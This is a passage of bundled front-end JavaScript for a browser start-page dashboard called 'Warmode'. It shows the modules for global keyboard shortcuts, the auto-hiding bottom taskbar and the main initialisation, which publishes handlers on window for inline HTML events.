    var gmail = __req("gmail");
    var toggleGmailMenu = gmail.toggleGmailMenu;
    var closeGmailMenu = gmail.closeGmailMenu;
    var closeGmailModal = gmail.closeGmailModal;
    var scratchpad = __req("scratchpad");
    var toggleScratchpad = scratchpad.toggleScratchpad;
    var audio = __req("audio");
    var cycleAudio = audio.cycleAudio;
    var breathing = __req("breathing");
    var toggleBreathing = breathing.toggleBreathing;
    var stopBreathingGuide = breathing.stopBreathingGuide;
    var theme = __req("theme");
    var cycleTheme = theme.cycleTheme;
    var toggleDarkMode = theme.toggleDarkMode;
    var closeThemeModal = theme.closeThemeModal;
    var edit = __req("edit");
    var toggleEditMode = edit.toggleEditMode;
    var shortcuts = __req("shortcuts");
    var toggleShortcutsModal = shortcuts.toggleShortcutsModal;
    var closeShortcutsModal = shortcuts.closeShortcutsModal;
    var overlay = __req("overlay");
    var closeCheatOverlay = overlay.closeCheatOverlay;
    var closeOmniSuggestions = overlay.closeOmniSuggestions;
    var bookmarks = __req("bookmarks");
    var closeSiteModal = bookmarks.closeSiteModal;
    var dock = __req("dock");
    var closeDockModal = dock.closeDockModal;
    var tools = __req("tools");
    var closeToolModal = tools.closeToolModal;

/**
 * Keyboard Module - Global keyboard shortcuts
 */















const MODAL_IDS = ['site-modal', 'dock-modal', 'gmail-modal', 'tool-modal', 'shortcuts-modal', 'theme-modal'];

function initKeyboard() {
  document.addEventListener('keydown', handleKeydown);
  document.addEventListener('click', handleClick);
}

function focusSearch(select = true) {
  const q = document.getElementById('q');
  if (!q) return;
  q.focus();
  if (select && typeof q.select === 'function') q.select();
}

function handleKeydown(e) {
  if ((e.metaKey || e.ctrlKey) && !e.altKey && (e.code === 'KeyK' || e.key === 'k' || e.key === 'K')) {
    e.preventDefault();
    focusSearch();
    return;
  }

  const active = document.activeElement;
  const tag = active ? active.tagName : '';
  const isTyping = tag === 'INPUT' || tag === 'TEXTAREA' || (active && active.isContentEditable);
  const isEmptySearch = active && active.id === 'q' && !active.value;
  const isAltGraph = typeof e.getModifierState === 'function' && e.getModifierState('AltGraph');

  if (e.altKey && !e.metaKey && !e.ctrlKey && !isAltGraph && (!isTyping || isEmptySearch)) {
    const handlers = {
      KeyZ: toggleZenMode,
      KeyP: togglePomodoro,
      KeyM: () => toggleGmailMenu(e),
      KeyS: toggleScratchpad,
      KeyA: cycleAudio,
      KeyB: toggleBreathing,
      KeyT: cycleTheme,
      KeyL: toggleDarkMode,       // Alt+L / Option+L (Alt+D conflicts with browser address bar)
      KeyG: toggleEditMode,       // Alt+G / Option+G (Alt+E conflicts with browser Edit menu)
      KeyK: toggleShortcutsModal,
    };
    const handler = handlers[e.code];
    if (handler) {
      e.preventDefault();
      handler();
      return;
    }
  }

  if (e.key === 'Escape') {
    closeGmailMenu();
    closeFocusPopover();
    closeCheatOverlay();
    closeOmniSuggestions();
    closeSiteModal();
    closeDockModal();
    closeGmailModal();
    closeToolModal();
    closeShortcutsModal();
    closeThemeModal();
    stopBreathingGuide();
    const sp = document.getElementById('scratchpad-wrap');
    if (sp) sp.classList.remove('show');
    const padBtn = document.querySelector('#hint button[onclick*="toggleScratchpad"]');
    if (padBtn) padBtn.setAttribute('aria-pressed', 'false');
    return;
  }

  if (e.key === '/' && !isTyping) {
    e.preventDefault();
    focusSearch(false);
  }
}

function handleClick(e) {
  const target = e.target;
  if (!target || !(target instanceof Node)) return;

  const dockWrap = document.getElementById('dock-wrap');
  const gmailModal = document.getElementById('gmail-modal');
  const insideDock = dockWrap && dockWrap.contains(target);
  const insideGmailModal = gmailModal && gmailModal.contains(target);
  if (!insideDock && !insideGmailModal) closeGmailMenu();

  const shortcutsModal = document.getElementById('shortcuts-modal');
  const insideShortcutsAction = shortcutsModal && target !== shortcutsModal && shortcutsModal.contains(target);
  const searchArea = document.getElementById('search-area');
  if ((!searchArea || !searchArea.contains(target)) && !insideShortcutsAction) {
    closeCheatOverlay();
    closeOmniSuggestions();
  }

  const focusPopover = document.getElementById('focus-popover');
  const sysStatus = document.getElementById('sys-status');
  if (focusPopover && focusPopover.classList.contains('show')) {
    const insideFocus = focusPopover.contains(target) || (sysStatus && sysStatus.contains(target));
    if (!insideFocus) closeFocusPopover();
  }

  const closeModalById = {
    'site-modal': closeSiteModal,
    'dock-modal': closeDockModal,
    'gmail-modal': closeGmailModal,
    'tool-modal': closeToolModal,
    'shortcuts-modal': closeShortcutsModal,
    'theme-modal': closeThemeModal,
    'breathe-overlay': stopBreathingGuide,
  };
  const id = target.id;
  if (id && Object.prototype.hasOwnProperty.call(closeModalById, id)) {
    closeModalById[id]();
  }
}

    exports["initKeyboard"] = initKeyboard;
    exports["focusSearch"] = focusSearch;
  });

  __def("taskbar", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;

/**
 * Taskbar Module - Bottom shortcut bar visibility
 *
 * Controls the always-visible bottom shortcut bar (`#hint`). Supports three
 * persisted behaviours, restored on refresh:
 *
 *   - 'always'  : bar stays visible (default)
 *   - 'autohide': bar hides when the mouse leaves the bottom edge, reappears
 *                 when the mouse approaches the bottom edge, and stays visible
 *                 while the pointer is over the bar
 *   - 'hidden'  : bar stays hidden until the toggle is used
 *
 * The temporary auto-hide show/hide is interaction state only; it never
 * overwrites the saved preference. A dedicated toggle button (always
 * reachable, even when the bar is hidden) cycles the persisted behaviour and
 * reflects the current state in its icon/label.
 */



const PREF_KEY = 'TASKBAR_VIS';
const MODES = ['always', 'autohide', 'hidden'];

const EDGE_THRESHOLD = 64; // px from the bottom edge that counts as "near"
const HIDE_DELAY = 1500;   // ms before auto-hide fires after leaving the edge

let hintEl = null;
let toggleEl = null;
let mode = 'always';
let hideTimer = null;
let pointerOverHint = false;
let pointerInEdge = false;

function getMode() {
  const stored = store.get(PREF_KEY);
  return MODES.includes(stored) ? stored : 'always';
}

function setMode(next) {
  if (!MODES.includes(next)) return;
  mode = next;
  store.set(PREF_KEY, mode);
  apply();
}

function iconFor(m) {
  return m === 'always' ? '📌' : m === 'autohide' ? '↕' : '❌';
}

function labelFor(m) {
  return {
    always: 'Taskbar: always visible',
    autohide: 'Taskbar: auto-hide',
    hidden: 'Taskbar: hidden',
  }[m];
}

function isTemporarilyVisible() {
  return hintEl ? hintEl.dataset.visibility !== 'hidden' : false;
}

function apply() {
  if (!hintEl || !toggleEl) return;
  const hidden = mode === 'hidden';
  hintEl.dataset.visibility = hidden ? 'hidden' : 'visible';
  hintEl.setAttribute('aria-hidden', hidden ? 'true' : 'false');
  toggleEl.textContent = iconFor(mode);
  const label = labelFor(mode);
  toggleEl.setAttribute('aria-label', label);
  toggleEl.setAttribute('title', label);
  toggleEl.dataset.mode = mode;
  toggleEl.setAttribute('aria-pressed', String(mode !== 'hidden'));

  if (mode === 'autohide') {
    // Start visible, then hide after delay when pointer is not near/over.
    show();
    if (!pointerOverHint && !pointerInEdge) scheduleHide();
  } else {
    cancelHide();
  }
}

function show() {
  if (!hintEl) return;
  cancelHide();
  hintEl.dataset.visibility = 'visible';
  hintEl.setAttribute('aria-hidden', 'false');
}

function hide() {
  if (!hintEl) return;
  if (mode !== 'autohide') return;
  if (pointerOverHint || pointerInEdge) return;
  hintEl.dataset.visibility = 'hidden';
  hintEl.setAttribute('aria-hidden', 'true');
}

function scheduleHide() {
  cancelHide();
  if (mode !== 'autohide') return;
  hideTimer = setTimeout(hide, HIDE_DELAY);
}

function cancelHide() {
  if (hideTimer) {
    clearTimeout(hideTimer);
    hideTimer = null;
  }
}

function onToggle() {
  const idx = MODES.indexOf(mode);
  setMode(MODES[(idx + 1) % MODES.length]);
  if (typeof window.showToast === 'function') {
    window.showToast(labelFor(mode));
  }
}

function updateEdgeState(clientY) {
  const nearBottom = typeof clientY === 'number' && clientY > window.innerHeight - EDGE_THRESHOLD;
  pointerInEdge = nearBottom;
  if (mode !== 'autohide') return;
  if (nearBottom || pointerOverHint) {
    show();
  } else {
    scheduleHide();
  }
}

function onPointerMove(e) {
  if (mode !== 'autohide') return;
  updateEdgeState(e.clientY);
}

function onPointerDown(e) {
  if (mode !== 'autohide') return;
  // Touch/click near bottom edge reveals the bar.
  const y = e.clientY ?? (e.touches && e.touches[0] ? e.touches[0].clientY : undefined);
  updateEdgeState(y);
}

function onHintEnter() {
  pointerOverHint = true;
  if (mode === 'autohide') show();
}

function onHintLeave() {
  pointerOverHint = false;
  if (mode === 'autohide') scheduleHide();
}

function onHintFocusIn() {
  pointerOverHint = true;
  if (mode === 'autohide') show();
}

function onHintFocusOut(e) {
  const next = e.relatedTarget;
  if (next && hintEl && hintEl.contains(next)) return;
  pointerOverHint = false;
  if (mode === 'autohide') scheduleHide();
}

function initTaskbar() {
  hintEl = document.getElementById('hint');
  toggleEl = document.getElementById('taskbar-toggle');
  if (!hintEl || !toggleEl) return;

  mode = getMode();

  toggleEl.type = 'button';
  toggleEl.addEventListener('click', onToggle);

  hintEl.addEventListener('mouseenter', onHintEnter);
  hintEl.addEventListener('mouseleave', onHintLeave);
  hintEl.addEventListener('focusin', onHintFocusIn);
  hintEl.addEventListener('focusout', onHintFocusOut);
  // Keep visible while interacting by touch.
  hintEl.addEventListener('touchstart', () => {
    pointerOverHint = true;
    if (mode === 'autohide') show();
  }, { passive: true });
  hintEl.addEventListener('touchend', () => {
    pointerOverHint = false;
    if (mode === 'autohide') scheduleHide();
  }, { passive: true });

  // Edge detection for mouse and touch pointers.
  window.addEventListener('mousemove', onPointerMove, { passive: true });
  window.addEventListener('pointerdown', onPointerDown, { passive: true });
  window.addEventListener('touchstart', (e) => {
    const t = e.touches && e.touches[0];
    if (t) onPointerDown(t);
  }, { passive: true });

  apply();
}

    exports["initTaskbar"] = initTaskbar;
  });

  __def("main", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var restoreDefaultSites = storage.restoreDefaultSites;
    var dock = __req("dock");
    var initDock = dock.initDock;
    var openDockModal = dock.openDockModal;
    var closeDockModal = dock.closeDockModal;
    var saveDockSite = dock.saveDockSite;
    var renderDock = dock.renderDock;
    var bookmarks = __req("bookmarks");
    var initBookmarks = bookmarks.initBookmarks;
    var openSiteModal = bookmarks.openSiteModal;
    var closeSiteModal = bookmarks.closeSiteModal;
    var saveNewSite = bookmarks.saveNewSite;
    var renderBookmarks = bookmarks.renderBookmarks;
    var gmail = __req("gmail");
    var initGmail = gmail.initGmail;
    var openGmailModal = gmail.openGmailModal;
    var closeGmailModal = gmail.closeGmailModal;
    var saveGmailAccount = gmail.saveGmailAccount;
    var closeGmailMenu = gmail.closeGmailMenu;
    var toggleGmailMenu = gmail.toggleGmailMenu;
    var tools = __req("tools");
    var initTools = tools.initTools;
    var openToolModal = tools.openToolModal;
    var closeToolModal = tools.closeToolModal;
    var saveCustomTool = tools.saveCustomTool;
    var runQuickCmd = tools.runQuickCmd;
    var fillQuickCmd = tools.fillQuickCmd;
    var editCurrentCheatSheet = tools.editCurrentCheatSheet;
    var setToolModalMode = tools.setToolModalMode;
    var widget = __req("widget");
    var initWidget = widget.initWidget;
    var initWidgetEvents = widget.initWidgetEvents;
    var switchWidgetTab = widget.switchWidgetTab;
    var clearDoneTodos = widget.clearDoneTodos;
    var addTodo = widget.addTodo;
    var addHabit = widget.addHabit;
    var addSnippet = widget.addSnippet;
    var search = __req("search");
    var initSearch = search.initSearch;
    var handleSearch = search.handleSearch;
    var timer = __req("timer");
    var initTimer = timer.initTimer;
    var startCustomPomodoro = timer.startCustomPomodoro;
    var togglePomodoro = timer.togglePomodoro;
    var resetStatus = timer.resetStatus;
    var toggleFocusPopover = timer.toggleFocusPopover;
    var closeFocusPopover = timer.closeFocusPopover;
    var audio = __req("audio");
    var initAudio = audio.initAudio;
    var cycleAudio = audio.cycleAudio;
    var scratchpad = __req("scratchpad");
    var initScratchpad = scratchpad.initScratchpad;
    var toggleScratchpad = scratchpad.toggleScratchpad;
    var downloadScratchpad = scratchpad.downloadScratchpad;
    var renderPomoChart = scratchpad.renderPomoChart;
    var backup = __req("backup");
    var exportAllData = backup.exportAllData;
    var triggerImportData = backup.triggerImportData;
    var importAllData = backup.importAllData;
    var hero = __req("hero");
    var initHero = hero.initHero;
    var saveHeroText = hero.saveHeroText;
    var theme = __req("theme");
    var initTheme = theme.initTheme;
    var cycleTheme = theme.cycleTheme;
    var toggleDarkMode = theme.toggleDarkMode;
    var getActiveTheme = theme.getActiveTheme;
    var toggleThemeModal = theme.toggleThemeModal;
    var closeThemeModal = theme.closeThemeModal;
    var cycleFaviconMode = theme.cycleFaviconMode;
    var initFaviconUI = theme.initFaviconUI;
    var cycleLinkOpenMode = theme.cycleLinkOpenMode;
    var initLinkUI = theme.initLinkUI;
    var edit = __req("edit");
    var initEditMode = edit.initEditMode;
    var toggleEditMode = edit.toggleEditMode;
    var keyboard = __req("keyboard");
    var initKeyboard = keyboard.initKeyboard;
    var taskbar = __req("taskbar");
    var initTaskbar = taskbar.initTaskbar;
    var shortcuts = __req("shortcuts");
    var toggleShortcutsModal = shortcuts.toggleShortcutsModal;
    var closeShortcutsModal = shortcuts.closeShortcutsModal;
    var zen = __req("zen");
    var toggleZenMode = zen.toggleZenMode;
    var initZen = zen.initZen;
    var breathing = __req("breathing");
    var toggleBreathing = breathing.toggleBreathing;
    var focus = __req("focus");
    var setFocus = focus.setFocus;
    var clearFocus = focus.clearFocus;
    var renderFocus = focus.renderFocus;
    var core = __req("core");
    var showToast = core.showToast;
    var overlay = __req("overlay");
    var closeCheatOverlay = overlay.closeCheatOverlay;
    var closeOmniSuggestions = overlay.closeOmniSuggestions;
    var copyOverlayText = overlay.copyOverlayText;

/**
 * Main Entry Point - Initialize all modules
 */

























/* ------------------------------------------------------------------
 * Global bridge for inline HTML event handlers (onclick="...").
 * Inline attributes resolve against `window`, so every handler used in
 * index.html must be published here.
 * ------------------------------------------------------------------ */
const GLOBAL_HANDLERS = {
  // Dock
  openDockModal, closeDockModal, saveDockSite,
  // Bookmarks
  openSiteModal, closeSiteModal, saveNewSite,
  // Gmail
  openGmailModal, closeGmailModal, saveGmailAccount, closeGmailMenu, toggleGmailMenu,
  // Tools / cheat-sheets
  openToolModal, closeToolModal, saveCustomTool, runQuickCmd, fillQuickCmd,
  editCurrentCheatSheet, setToolModalMode,
  // Search / overlay
  handleSearch, closeCheatOverlay, closeOmniSuggestions, copyOverlayText,
  // Widget (tasks / habits / snippets)
  switchWidgetTab, clearDoneTodos, addTodo, addHabit, addSnippet,
  // Timer
  startCustomPomodoro, togglePomodoro, resetStatus, toggleFocusPopover, closeFocusPopover,
  // Audio / scratchpad / backup
  cycleAudio, toggleScratchpad, downloadScratchpad,
  exportAllData, triggerImportData, importAllData,
  // Appearance
  cycleTheme, toggleDarkMode, toggleThemeModal, closeThemeModal,
  // Favicon privacy mode: cycle + re-render bookmarks & dock so icons update.
  cycleFaviconModeHandler: () => {
    const mode = cycleFaviconMode();
    renderBookmarks();
    renderDock();
    const msg = mode === 'google'
      ? 'Favicons: Google (sends bookmarked domains to google.com)'
      : mode === 'letter'
        ? 'Favicons: Local Letter Icons (offline)'
        : 'Favicons: Off (offline)';
    showToast(msg);
  },
  // Link opening preference: current tab vs new tab (+ re-render links).
  cycleLinkOpenModeHandler: () => {
    const mode = cycleLinkOpenMode();
    renderBookmarks();
    renderDock();
    showToast(mode === 'newtab' ? 'Links: Open in New Tab' : 'Links: Open in Current Tab');
  },
  // Hero / edit / zen / breathing
  saveHeroText, toggleEditMode, toggleZenMode, toggleBreathing,
  // Shortcuts modal
  toggleShortcutsModal, closeShortcutsModal,
  // Focus
  setFocus, clearFocus, renderFocus,
  // Toasts + reset
  showToast, restoreDefaultSites,
};

Object.entries(GLOBAL_HANDLERS).forEach(([name, fn]) => {
  window[name] = fn;
});

// Expose store for debugging / power users.
window.store = store;

let initialized = false;

function updateKeyboardHints() {
  const isMac = typeof navigator !== 'undefined' && /Mac|iPhone|iPad|iPod/i.test(navigator.platform || navigator.userAgent || '');
  document.querySelectorAll('kbd[data-k]').forEach(k => {
    const sep = k.dataset.sep || '';
    const prefix = isMac ? `⌥${sep}` : `Alt${sep || '+'}`;
    k.textContent = prefix + k.dataset.k;
  });
  document.querySelectorAll('kbd[data-combo="search"]').forEach(k => {
    k.textContent = isMac ? '/ or ⌘K' : '/ or Ctrl+K';
  });
  const q = document.getElementById('q');
  if (q && !isMac) {
    q.placeholder = q.placeholder.replace('⌘K', 'Ctrl+K');
  }
  if (!isMac) {
    document.querySelectorAll('[title*="⌥"]').forEach(el => {
      el.title = el.title.replace(/⌥/g, 'Alt+');
    });
  }
}

function init() {
  if (initialized) return;
  initialized = true;

  const steps = [
    ['theme', initTheme],
    ['favicon', initFaviconUI],
    ['link', initLinkUI],
    ['hero', initHero],
    ['edit', initEditMode],
    ['dock', initDock],
    ['bookmarks', initBookmarks],
    ['gmail', initGmail],
    ['tools', initTools],
    ['widget', initWidget],
    ['widgetEvents', initWidgetEvents],
    ['search', initSearch],
    ['timer', initTimer],
    ['audio', initAudio],
    ['scratchpad', initScratchpad],
    ['keyboard', initKeyboard],
    ['taskbar', initTaskbar],
    ['zen', initZen],
  ];

  const failed = [];
  for (const [name, fn] of steps) {
    try {
      fn();
    } catch (e) {
      console.error(`Warmode: initialization failed — ${name}`, e);
      failed.push(name);
    }
  }

  try { renderFocus(); } catch (e) { console.error('Warmode: renderFocus failed', e); }
  try { renderPomoChart(); } catch (e) { console.error('Warmode: renderPomoChart failed', e); }
  try { updateKeyboardHints(); } catch (e) { console.error('Warmode: updateKeyboardHints failed', e); }

  try {
    const themeNameEl = document.getElementById('theme-name');
    const activeTheme = getActiveTheme();
    if (themeNameEl && activeTheme) themeNameEl.textContent = activeTheme.name;
  } catch (e) { console.error('Warmode: theme label re-assert failed', e); }

  if (failed.length) {
    showToast(`⚠ Some modules failed to initialize: ${failed.join(', ')}`);
  }
}

if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', init);
} else {
  init();
}

  });

  // Entry point: requiring main runs its DOMContentLoaded bootstrap.
  __req('main');

  global.WarMode = { modules: __modules, req: __req };
})(typeof window !== 'undefined' ? window : globalThis);
